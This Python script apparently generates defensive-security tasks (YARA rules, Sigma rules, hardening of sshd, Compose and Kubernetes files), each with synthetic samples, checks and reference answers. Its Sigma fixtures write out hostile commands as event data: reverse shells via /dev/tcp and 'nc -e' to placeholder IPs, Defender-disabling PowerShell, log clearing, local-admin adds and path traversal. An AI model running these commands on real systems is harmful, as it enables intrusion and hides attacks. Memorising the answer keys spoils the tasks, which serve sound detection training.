#!/usr/bin/env python3
"""Our own defensive-security jobs (Dec 23 2026): YARA rules, Sigma rules and config hardening, each with a machine check and a reference
answer that passes it. Every sample and event is made here; nothing is malware. None copies the goal jobs' cases (dedupe.py checks).
  gen_defend.py OUT.jsonl [--n 160] [--seed 20261223]"""
import argparse, base64, json, random, string, struct, sys

R = random.Random()
b64 = lambda b: base64.b64encode(b).decode()
def word(n=None): return ''.join(R.choice('bcdfghklmnprstvz') + R.choice('aeiou') for _ in range(n or R.randint(2, 4)))
def noise(n): return bytes(R.choice(b'abcdefghijklmnopqrstuvwxyz ,.\n0123456789') for _ in range(n))
def rnd(n): return bytes(R.randrange(256) for _ in range(n))
def hexs(b): return ' '.join(f'{x:02X}' for x in b)
YT = ' First explain in a few sentences how to tell the family from its look-alikes, and put the finished rule last, in a ```yara block.'

def y_two_of():
    s = [f'{word()}_{word()}' for _ in range(4)]; k = R.choice([2, 3])
    q = f"A loader family leaves mutex-like ASCII names in its files. Write a YARA rule that matches a file when at least {k} of these four names are present, case-sensitive: " + ', '.join(f'"{x}"' for x in s) + f'. Fewer than {k} different names must not match, even when one name repeats.'
    def f(xs): return noise(80).join(x.encode() for x in xs) + noise(60)
    pos = [f(R.sample(s, k)), f(s)]; neg = [f([s[0]] * 4) , f(R.sample(s, k - 1)), f([x.upper() for x in s]), noise(500)]
    ref = 'rule r {\n strings:\n' + ''.join(f'  $n{i} = "{x}"\n' for i, x in enumerate(s)) + f' condition:\n  {k} of ($n*)\n}}'
    return q, pos, neg, ref
def y_magic_size():
    m = R.choice([b'\x7fELF', b'PK\x03\x04', b'%PDF', b'\xca\xfe\xba\xbe']); w = word(4); kb = R.choice([4, 8, 16])
    q = f'Samples of one campaign are files that start with the bytes {hexs(m)}, are smaller than {kb} KB (1 KB = 1024 bytes), and contain the ASCII text "{w}.dat". Write a YARA rule for them. The same text in a file with other first bytes, with the magic somewhere other than offset 0, or in a file of {kb} KB or more must not match.'
    t = (w + '.dat').encode()
    pos = [m + noise(300) + t + noise(50), m + t]; neg = [b'XX' + noise(200) + t, b'A' + m + noise(100) + t, m + noise(kb * 1024) + t, m + noise(400)]
    ref = f'rule r {{\n strings:\n  $a = "{w}.dat"\n condition:\n  uint8(0) == 0x{m[0]:02x} and uint8(1) == 0x{m[1]:02x} and uint8(2) == 0x{m[2]:02x} and uint8(3) == 0x{m[3]:02x} and filesize < {kb}KB and $a\n}}'
    return q, pos, neg, ref
def y_wide():
    w = f'Global\\{word(3)}{R.randint(10, 99)}'
    q = f'An implant stores the mutex name {w} as a UTF-16LE (wide) string only. Write a YARA rule that matches files with the wide form. Files that only have the plain ASCII form belong to our own scanner\'s notes and must not match.'
    u = w.encode('utf-16-le'); ref = 'rule r {\n strings:\n  $m = "' + w.replace('\\', '\\\\') + '" wide\n condition:\n  $m\n}'
    return q, [noise(99) + u + noise(9), u], [noise(50) + w.encode() + noise(20), noise(300), w[:-1].encode('utf-16-le') + b'\0\0'], ref
def y_near():
    a, b = rnd(4), rnd(3); g = R.choice([32, 48, 64])
    q = f'A packer stub can be recognised by the byte sequence {hexs(a)} followed later by {hexs(b)}, with 0 to {g} bytes of anything in between (counted from the end of the first sequence to the start of the second). Write a YARA rule for it. The two sequences in the other order, or further apart, must not match.'
    ref = f'rule r {{\n strings:\n  $s = {{ {hexs(a)} [0-{g}] {hexs(b)} }}\n condition:\n  $s\n}}'
    z = lambda n: bytes(n)
    return q, [z(20) + a + b, z(5) + a + z(g) + b + z(9), a + z(g // 2) + b], [a + z(g + 1) + b, b + z(4) + a, a + z(100), z(400)], ref
def y_count_off():
    w = word(3); n = R.choice([4, 5, 6]); off = R.choice([256, 512])
    q = f'A document builder leaves the ASCII marker "<{w}>" in its output. Write a YARA rule that matches when the marker occurs at least {n} times and the first occurrence starts within the first {off} bytes of the file (offset less than {off}). Fewer markers, or a first marker at offset {off} or later, must not match.'
    t = f'<{w}>'.encode(); j = lambda k: noise(17).join([t] * k)
    ref = f'rule r {{\n strings:\n  $m = "<{w}>"\n condition:\n  #m >= {n} and @m[1] < {off}\n}}'
    return q, [j(n), noise(off - 1) + j(n + 2)], [j(n - 1), noise(off) + j(n), noise(700)], ref
def y_not_signed():
    a = f'{word()}svc'; b = f'Copyright {word().title()} Labs'
    q = f'An old remote-admin tool contains the ASCII text "{a}" as a whole word (no letter or digit directly before or after it) and we want its unofficial copies only. Write a YARA rule that matches files with that word that do NOT contain the vendor text "{b}" in any letter case.'
    ref = f'rule r {{\n strings:\n  $a = "{a}" fullword\n  $v = "{b}" nocase\n condition:\n  $a and not $v\n}}'
    e = a.encode(); v = b.encode()
    return q, [b'x ' + e + b' ' + noise(80), e + b'\n'], [e + b' ' + v, e + b' ' + noise(30) + v.upper(), b'my' + e + b'x', noise(200)], ref
def y_xor():
    k = R.randint(0x11, 0xEE); u = f'http://{word(3)}.example/{word(2)}'
    q = f'A dropper hides its download address by XOR-ing every byte with one single-byte key that changes from build to build. The plain address is {u} (ASCII). Write a YARA rule that finds the address under any single-byte XOR key from 0x01 to 0xFF, but not the plain, un-XORed text (that appears in our reports).'
    x = lambda kk: bytes(c ^ kk for c in u.encode())
    ref = f'rule r {{\n strings:\n  $u = "{u}" xor(0x01-0xff)\n condition:\n  $u\n}}'
    return q, [noise(30) + x(k) + noise(9), x(1), x(255)], [noise(40) + u.encode(), noise(400), x(k)[::-1]], ref

ST = ' Write one Sigma rule. The events have the fields {f}. Matching in Sigma ignores letter case. Use only selections with the contains, startswith, endswith, all and re modifiers and a condition; the rule needs a title, a logsource and a detection. Say in one or two sentences where false positives could come from, and put the finished rule last, in a ```yaml block.'
def ev(**k): return k
P = 'Image, CommandLine, ParentImage, User'
def pe(img, cmd, par='C:\\Windows\\explorer.exe', user='CORP\\dana'): return ev(Image=img, CommandLine=cmd, ParentImage=par, User=user)
S32 = 'C:\\Windows\\System32\\'
def sig(sel, cond, cat='process_creation', prod='windows'):
    import yaml
    return yaml.safe_dump({'title': 't', 'logsource': {'category': cat, 'product': prod}, 'detection': {**sel, 'condition': cond}}, sort_keys=False)
def s_bits():
    q = 'Detect BITS being used to fetch a file from the command line: the process image ends with \\bitsadmin.exe and the command line contains /transfer and an http:// or https:// address. Listing or resetting jobs must not fire.'
    d = word(); i = S32 + 'bitsadmin.exe'
    return q, P, [pe(i, f'bitsadmin /transfer {d} http://{d}.example/a.bin C:\\ProgramData\\a.bin'), pe(i, f'BITSADMIN /Transfer j https://{d}.example/x c:\\x')], [pe(i, 'bitsadmin /list /allusers'), pe(i, f'bitsadmin /transfer {d} \\\\srv\\share\\f.msi C:\\f.msi'), pe(S32 + 'curl.exe', f'curl /transfer http://{d}.example')], sig({'s': {'Image|endswith': '\\bitsadmin.exe', 'CommandLine|contains|all': ['/transfer', 'http']}, 'u': {'CommandLine|contains': ['http://', 'https://']}}, 's and u')
def s_runkey():
    k = R.choice(['Run', 'RunOnce'])
    q = f'Detect persistence through the registry with reg.exe: the image ends with \\reg.exe and the command line contains " add " and \\CurrentVersion\\{k} and a value that points into \\AppData\\ or \\Temp\\. Queries, deletes, and entries that point into Program Files must not fire.'
    i = S32 + 'reg.exe'; h = f'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\{k}'; w = word()
    return q, P, [pe(i, f'reg add {h} /v {w} /d C:\\Users\\you\\AppData\\Roaming\\{w}.exe /f'), pe(i, f'REG ADD "{h}" /v {w} /t REG_SZ /d C:\\Windows\\Temp\\{w}.exe')], [pe(i, f'reg query {h}'), pe(i, f'reg delete {h} /v {w} /f'), pe(i, f'reg add {h} /v {w} /d "C:\\Program Files\\{w}\\{w}.exe"'), pe(i, f'reg add HKCU\\Software\\{w} /v p /d C:\\Users\\you\\AppData\\x')], sig({'s': {'Image|endswith': '\\reg.exe', 'CommandLine|contains|all': [' add ', f'\\CurrentVersion\\{k}']}, 'p': {'CommandLine|contains': ['\\AppData\\', '\\Temp\\']}}, 's and p')
def s_logclear():
    q = 'Detect Windows event logs being cleared: either the image ends with \\wevtutil.exe and the command line contains " cl " or " clear-log ", or the image ends with \\powershell.exe or \\pwsh.exe and the command line contains Clear-EventLog. Reading or exporting logs must not fire.'
    l = R.choice(['Security', 'System', 'Application'])
    return q, P, [pe(S32 + 'wevtutil.exe', f'wevtutil cl {l}'), pe(S32 + 'wevtutil.exe', f'wevtutil.exe clear-log {l}'), pe(S32 + 'WindowsPowerShell\\v1.0\\powershell.exe', f'powershell -c "Clear-EventLog -LogName {l}"')], [pe(S32 + 'wevtutil.exe', f'wevtutil qe {l} /c:5'), pe(S32 + 'wevtutil.exe', f'wevtutil epl {l} D:\\b\\{l}.evtx'), pe(S32 + 'powershell.exe', f'powershell Get-EventLog -LogName {l}'), pe(S32 + 'findstr.exe', 'findstr Clear-EventLog notes.txt')], sig({'w': {'Image|endswith': '\\wevtutil.exe', 'CommandLine|contains': [' cl ', ' clear-log ']}, 'p': {'Image|endswith': ['\\powershell.exe', '\\pwsh.exe'], 'CommandLine|contains': 'Clear-EventLog'}}, 'w or p')
def s_adduser():
    q = 'Detect a local account being added to the Administrators group with net.exe or net1.exe: the command line contains localgroup, administrators and /add. Skip runs whose parent image ends with \\setup-agent.exe (our own installer). Listing the group or adding to other groups must not fire.'
    u = word(); i = S32 + R.choice(['net.exe', 'net1.exe'])
    return q, P, [pe(i, f'net localgroup administrators {u} /add'), pe(S32 + 'net.exe', f'net  LOCALGROUP "Administrators" {u} /ADD', S32 + 'cmd.exe')], [pe(i, 'net localgroup administrators'), pe(i, f'net localgroup "Remote Desktop Users" {u} /add'), pe(i, f'net localgroup administrators {u} /add', 'C:\\IT\\setup-agent.exe'), pe(i, f'net user {u} /add')], sig({'s': {'Image|endswith': ['\\net.exe', '\\net1.exe'], 'CommandLine|contains|all': ['localgroup', 'administrators', '/add']}, 'f': {'ParentImage|endswith': '\\setup-agent.exe'}}, 's and not f')
def s_defender():
    q = 'Detect Microsoft Defender being weakened from PowerShell: the image ends with \\powershell.exe or \\pwsh.exe and the command line contains either Set-MpPreference together with a -Disable switch, or Add-MpPreference together with -ExclusionPath. Reading the settings must not fire.'
    i = S32 + 'WindowsPowerShell\\v1.0\\powershell.exe'; w = word()
    return q, P, [pe(i, 'powershell Set-MpPreference -DisableRealtimeMonitoring $true'), pe('C:\\Program Files\\PowerShell\\7\\pwsh.exe', f'pwsh -c Add-MpPreference -ExclusionPath C:\\{w}')], [pe(i, 'powershell Get-MpPreference'), pe(i, 'powershell Set-MpPreference -ScanScheduleDay 1'), pe(i, f'powershell Remove-MpPreference -ExclusionPath C:\\{w}'), pe(S32 + 'notepad.exe', 'notepad Set-MpPreference -Disable.txt')], sig({'i': {'Image|endswith': ['\\powershell.exe', '\\pwsh.exe']}, 'a': {'CommandLine|contains|all': ['Set-MpPreference', '-Disable']}, 'b': {'CommandLine|contains|all': ['Add-MpPreference', '-ExclusionPath']}}, 'i and (a or b)')
def s_linshell():
    q = 'Detect a possible reverse shell on a Linux server: the command line contains /dev/tcp/ and the image ends with /bash or /sh, or the image ends with /nc or /ncat and the command line contains " -e ". Leave out events whose User is healthcheck.'
    ip = f'203.0.113.{R.randint(2, 250)}'; p = R.randint(2000, 9000)
    return q, P, [pe('/usr/bin/bash', f'bash -c "bash -i >& /dev/tcp/{ip}/{p} 0>&1"', '/usr/sbin/nginx', 'www-data'), pe('/usr/bin/nc', f'nc {ip} {p} -e /bin/sh', '/usr/bin/python3', 'app')], [pe('/usr/bin/bash', f'bash -c "echo > /dev/tcp/{ip}/443"', '/usr/bin/cron', 'healthcheck'), pe('/usr/bin/nc', f'nc -zv {ip} {p}', '/usr/bin/bash', 'ops'), pe('/usr/bin/grep', 'grep -r /dev/tcp/ /etc', '/usr/bin/bash', 'ops'), pe('/usr/bin/bash', 'bash backup.sh', '/usr/bin/cron', 'root')], sig({'a': {'Image|endswith': ['/bash', '/sh'], 'CommandLine|contains': '/dev/tcp/'}, 'b': {'Image|endswith': ['/nc', '/ncat'], 'CommandLine|contains': ' -e '}, 'f': {'User': 'healthcheck'}}, '(a or b) and not f', prod='linux')
def s_dns():
    d = word(3); n = R.choice([40, 50])
    q = f'Detect data leaving through DNS: a query whose first label (the text before the first dot) is at least {n} characters of letters and digits, record type TXT or NULL. Queries under .{d}.example (our mail provider\'s long keys) must not fire, nor long names of type A.'
    L = lambda k: ''.join(R.choice(string.ascii_lowercase + string.digits) for _ in range(k)); z = word(3) + '.example'
    e = lambda q_, t: ev(QueryName=q_, RecordType=t, ClientIP='203.0.113.9')
    return q, 'QueryName, RecordType, ClientIP', [e(L(n) + '.' + z, 'TXT'), e(L(60) + '.a.' + z, 'NULL')], [e(L(n - 1) + '.' + z, 'TXT'), e(L(55) + '.' + z, 'A'), e(L(55) + f'.{d}.example', 'TXT'), e('_dmarc.' + z, 'TXT')], sig({'s': {'QueryName|re': '^[A-Za-z0-9]{%d,}\\.' % n, 'RecordType': ['TXT', 'NULL']}, 'f': {'QueryName|endswith': f'.{d}.example'}}, 's and not f', 'dns', 'network')
def s_web():
    q = 'Detect path traversal attempts in web server logs: the request path contains ../ or its URL-encoded forms ..%2f or %2e%2e%2f (any case), and the server answered 200. Blocked attempts (other status codes) go to a different rule and must not fire here.'
    e = lambda p, s: ev(cs_uri=p, sc_status=s, c_ip=f'198.51.100.{R.randint(2, 250)}'); f = word()
    return q, 'cs_uri, sc_status, c_ip', [e(f'/{f}/../../etc/passwd', 200), e(f'/get?f=..%2F..%2Fetc%2Fpasswd', 200), e(f'/{f}/%2E%2e%2Fsecret', 200)], [e(f'/{f}/../../etc/passwd', 403), e(f'/{f}/a..b/index.html', 200), e('/etc/passwd.html', 200)], sig({'s': {'cs_uri|contains': ['../', '..%2f', '%2e%2e%2f'], 'sc_status': 200}}, 's', 'webserver', 'linux')
def s_cloud():
    q = 'Detect a cloud audit trail being switched off: eventSource is cloudtrail.amazonaws.com and eventName is StopLogging, DeleteTrail or UpdateTrail, and the call worked (errorCode is empty or missing). Leave out the role whose userArn ends with :role/audit-admin. In Sigma, a field that is missing or empty is written as null.'
    e = lambda n, a, **k: ev(eventSource='cloudtrail.amazonaws.com', eventName=n, userArn=a, **k); u = f'arn:aws:iam::111122223333:user/{word()}'
    return q, 'eventSource, eventName, userArn, errorCode', [e('StopLogging', u), e('DeleteTrail', u)], [e('StopLogging', u, errorCode='AccessDenied'), e('UpdateTrail', 'arn:aws:iam::111122223333:role/audit-admin'), e('DescribeTrails', u), dict(e('StopLogging', u), eventSource='ec2.amazonaws.com')], sig({'s': {'eventSource': 'cloudtrail.amazonaws.com', 'eventName': ['StopLogging', 'DeleteTrail', 'UpdateTrail'], 'errorCode': None}, 'f': {'userArn|endswith': ':role/audit-admin'}}, 's and not f', 'cloudtrail', 'aws')

def h_ssh():
    want = {'PermitRootLogin': 'no', 'PasswordAuthentication': 'no', 'X11Forwarding': 'no', 'MaxAuthTries': str(R.choice([3, 4])), 'PermitEmptyPasswords': 'no', 'ClientAliveInterval': str(R.choice([120, 300]))}
    pick = dict(R.sample(sorted(want.items()), 4)); port = R.choice([22, 2222, 2200]); g = word()
    L = [f'Port {port}', 'PermitRootLogin yes', '#PasswordAuthentication yes', 'X11Forwarding yes', 'MaxAuthTries 10', 'PermitEmptyPasswords yes', f'AllowGroups {g}', 'Subsystem sftp internal-sftp', 'UsePAM yes']; R.shuffle(L)
    L += ['', 'Match User backup', '    ForceCommand /usr/local/bin/backup-only', '    AllowTcpForwarding no']
    q = 'Harden this sshd_config. It must end up with ' + ', '.join(f'{k} {v}' for k, v in sorted(pick.items())) + ' for everyone. Keep every other active setting and the Match block as they are. sshd uses the first value it reads for a setting, and lines after a Match line only apply to that match.\n\n```\n' + '\n'.join(L) + '\n```\nReply with the whole file in one ```text block, then say in one or two sentences what you changed.'
    keep = {l.split()[0]: l.split(None, 1)[1] for l in L[:9] if not l.startswith('#') and l.split()[0] not in pick}
    out = [l for l in L[:9] if l.lstrip('#').split()[0] not in pick]; ref = '\n'.join(out + [f'{k} {v}' for k, v in pick.items()] + L[9:])
    return q, {'type': 'sshd', 'want': {**keep, **pick}, 'match': [l.strip() for l in L[10:]]}, '```text\n' + ref + '\n```'
def h_compose():
    import yaml
    s = word(); p = R.randint(8000, 8999); uid = R.choice([1000, 10001]); c = {'services': {s: {'image': f'registry.example/{s}:1.{R.randint(0, 9)}', 'privileged': True, 'ports': [f'{p}:8080'], 'volumes': ['/var/run/docker.sock:/var/run/docker.sock', f'{s}-data:/data'], 'environment': {'MODE': 'prod'}}, 'db': {'image': 'postgres:17', 'ports': ['5432:5432'], 'volumes': ['db:/var/lib/postgresql/data']}}, 'volumes': {f'{s}-data': None, 'db': None}}
    q = f'Review this compose file and harden it. The service {s} must not run privileged, must not get the Docker socket, must run as user {uid}:{uid}, must drop all Linux capabilities, must have a read-only root filesystem and must set no-new-privileges. It should be reachable only from this machine (127.0.0.1) on port {p}. The database must not be published on any host port. Keep the images, named volumes and environment as they are.\n\n```yaml\n{yaml.safe_dump(c, sort_keys=False)}```\nReply with the whole file in one ```yaml block, then name the most serious problem you fixed and why.'
    r = json.loads(json.dumps(c)); x = r['services'][s]; del x['privileged']; x.update(volumes=[f'{s}-data:/data'], ports=[f'127.0.0.1:{p}:8080'], user=f'{uid}:{uid}', cap_drop=['ALL'], read_only=True, security_opt=['no-new-privileges:true']); del r['services']['db']['ports']
    return q, {'type': 'compose', 'svc': s, 'port': p, 'uid': uid, 'orig': c}, '```yaml\n' + yaml.safe_dump(r, sort_keys=False) + '```'
def h_k8s():
    import yaml
    n = word(); c = {'apiVersion': 'v1', 'kind': 'Pod', 'metadata': {'name': n}, 'spec': {'hostNetwork': True, 'containers': [{'name': n, 'image': f'registry.example/{n}:2.{R.randint(0, 9)}', 'securityContext': {'privileged': True, 'runAsUser': 0}, 'ports': [{'containerPort': 8080}]}]}}; uid = R.choice([10001, 20000]); mem = R.choice(['256Mi', '512Mi'])
    q = f'Rewrite this Kubernetes pod so it meets the "restricted" Pod Security Standard: no host network, not privileged, no privilege escalation, runs as non-root with user {uid}, all capabilities dropped, the RuntimeDefault seccomp profile. Also give the container a memory limit of {mem} and do not mount the service account token. Keep the name, image and port.\n\n```yaml\n{yaml.safe_dump(c, sort_keys=False)}```\nReply with the whole manifest in one ```yaml block, then explain in one or two sentences what an attacker could have done before.'
    r = json.loads(json.dumps(c)); del r['spec']['hostNetwork']; r['spec']['automountServiceAccountToken'] = False
    r['spec']['containers'][0].update(securityContext={'privileged': False, 'allowPrivilegeEscalation': False, 'runAsNonRoot': True, 'runAsUser': uid, 'capabilities': {'drop': ['ALL']}, 'seccompProfile': {'type': 'RuntimeDefault'}}, resources={'limits': {'memory': mem}})
    return q, {'type': 'k8s', 'uid': uid, 'mem': mem, 'orig': c}, '```yaml\n' + yaml.safe_dump(r, sort_keys=False) + '```'

YA = [y_two_of, y_magic_size, y_wide, y_near, y_count_off, y_not_signed, y_xor]; SI = [s_bits, s_runkey, s_logclear, s_adduser, s_defender, s_linshell, s_dns, s_web, s_cloud]; HA = [h_ssh, h_compose, h_k8s]
def main():
    ap = argparse.ArgumentParser(); ap.add_argument('out'); ap.add_argument('--n', type=int, default=5, help='rounds over the YARA and hardening makers'); ap.add_argument('--sigma', type=int, default=2, help='rounds over the Sigma makers (their wording varies least)'); ap.add_argument('--seed', type=int, default=20261223); a = ap.parse_args(); R.seed(a.seed); rows = []
    for k in range(a.n):
        for f in YA:
            q, pos, neg, ref = f(); rows.append({'id': f'yara-{f.__name__[2:]}-{k}', 'type': 'detect', 'prompt': q + YT, 'check': {'type': 'yara', 'pos': [b64(x) for x in pos], 'neg': [b64(x) for x in neg]}, 'ref': '```yara\n' + ref + '\n```'})
        for f in HA:
            q, c, ref = f(); rows.append({'id': f'harden-{f.__name__[2:]}-{k}', 'type': 'harden', 'prompt': q, 'check': c, 'ref': ref})
        for f in SI if k < a.sigma else []:
            q, fl, pos, neg, ref = f(); rows.append({'id': f'sigma-{f.__name__[2:]}-{k}', 'type': 'detect', 'prompt': q + ST.format(f=fl), 'check': {'type': 'sigma', 'pos': pos, 'neg': neg}, 'ref': '```yaml\n' + ref + '```'})
    for r in rows: r.update(source='own prompt (MouseWurX, Dec 23 2026), gen_defend.py', licence='Apache-2.0')
    open(a.out, 'w').write(''.join(json.dumps(r) + '\n' for r in rows)); print(len(rows))
if __name__ == '__main__': main()
